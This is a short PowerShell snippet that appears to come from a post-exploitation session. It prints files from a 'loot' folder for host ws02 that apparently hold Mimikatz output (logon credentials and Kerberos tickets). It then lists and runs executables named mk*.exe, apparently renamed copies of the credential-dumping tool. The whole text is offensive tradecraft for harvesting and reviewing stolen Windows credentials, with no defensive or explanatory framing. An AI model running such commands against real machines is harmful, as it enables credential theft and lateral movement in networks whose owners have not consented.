$ErrorActionPreference='Continue'
Get-Content C:\Temp\loot\ws02\mimi\logon.txt
"=== TICKCONTENT"; Get-Content C:\Temp\loot\ws02\mimi\tickets.txt
"=== MKLS"; Get-ChildItem C:\Temp\mk*.exe | % { "$($_.Length)|$($_.Name)" }
"=== TRYDIRECT"; & C:\Temp\mk_0.exe 2>&1 | Out-String | Select -First 1
